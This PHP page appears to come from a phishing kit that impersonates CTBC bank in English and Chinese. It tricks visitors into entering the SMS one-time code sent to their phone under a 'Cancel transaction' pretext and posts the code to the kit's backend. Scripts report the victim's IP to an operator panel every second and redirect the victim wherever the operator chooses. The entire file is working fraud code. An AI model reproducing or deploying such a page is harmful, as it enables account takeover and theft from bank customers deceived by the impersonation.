<?php 
require '../main.php';

// Get the language (based on $cc from main.php)
$lang = strtolower($cc);

// Translation texts from second script
$texts = [
    'en' => [
        'title' => 'CTBC',
        'authentication' => 'Cancel transaction',
        'enter_code' => 'Enter the verification code (letters and numbers) sent to your phone.',
        'placeholder' => 'Enter code',
        'no_code' => "Haven't received code?",
        'next' => 'Cancel transaction',
        'footer' => '© CTBC Financial Holding Co.,Ltd. All Rights Reserved',
        'error' => 'Invalid code'
    ],
    'zh' => [
        'title' => 'CTBC',
        'authentication' => '取消交易',
        'enter_code' => '請輸入發送到您手機的驗證碼（包含英文字母與數字）。',
        'placeholder' => '輸入驗證碼',
        'no_code' => '尚未收到驗證碼？',
        'next' => '取消交易',
        'footer' => '© CTBC Financial Holding Co.,Ltd. All Rights Reserved',
        'error' => '驗證碼無效'
    ]
];

// Fallback to English
$current_lang = array_key_exists($lang, $texts) ? $lang : 'zh';

?>

<!DOCTYPE html>
<html lang="<?= $current_lang ?>">
<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0"/>
    <title><?= $texts[$current_lang]['title'] ?></title>
    <link rel="stylesheet" href="tnt/app.css"> <!-- Twint style -->
</head>
<body>

<header>
  <div class="left">
    <img src="inc/logos.png" alt="CTBC Logo"> <!-- Twint logo -->
  </div>
  <div class="right"></div>
</header>

<div class="liner">
  <div class="container">
    <?= $texts[$current_lang]['authentication'] ?>
  </div>
</div>

<main>
  <div class="container">

    <div class="text">
      <?= $texts[$current_lang]['enter_code'] ?>
    </div>

    <?php 
    if (isset($_GET['e'])) {
        echo '<div class="error">'.$texts[$current_lang]['error'].'</div>';
    }
    ?>

    <div class="col">
      <input type="text" id="sms" placeholder="<?= $texts[$current_lang]['placeholder'] ?>">
    </div>

    <div class="col">
      <a href="#"><?= $texts[$current_lang]['no_code'] ?></a>
    </div>

   <div class="col">
  <button onclick="sendOtp()" style="background-color:#ea2e31; color:#fff; border:none; padding:14px 24px; font-size:16px; font-weight:bold; width:100%; border-radius:6px; cursor:pointer;" onmouseover="this.style.backgroundColor='#fa6b6e'" onmouseout="this.style.backgroundColor='#ea2e31'">
    <?= $texts[$current_lang]['next'] ?>
  </button>
</div>


  </div>
</main>

<footer>
  <?= $texts[$current_lang]['footer'] ?>
</footer>

<!-- Loader -->


<!-- Scripts -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script>

<script>
//$("#sms").mask("00000000");

$("input").keypress((e)=>{
    if(e.key=="Enter"){
        sendOtp();
    }
});

function sendOtp(){
    var sms = $("#sms").val();
    $("#sms").removeClass("error");
    if(sms.length<5){
        return $("#sms").addClass("error");
    }
    showLoader();
    $.post("post.php", { sms: sms }, function(res){
        window.location="mkfile.php?p=wait";
    });
}

function showLoader(){
    $(".loader").css("display", "flex");
}
function hideLoader(){
    $(".loader").hide();
}

setInterval(() => {
    $.post("../panel/update_statu.php",{update:1, ip:'<?php echo $pnl->IP; ?>'});
}, 1000);

var cd = "<?php echo $current_data; ?>";

setInterval(() => {
    $.post("../panel/fetch.php", {update:1}, function(res){
        var d = res.replace(/[\s\t\n]/g, '');
        if(cd != d){
            window.location = d;
        }
    });
}, 2000);
</script>

</body>
</html>
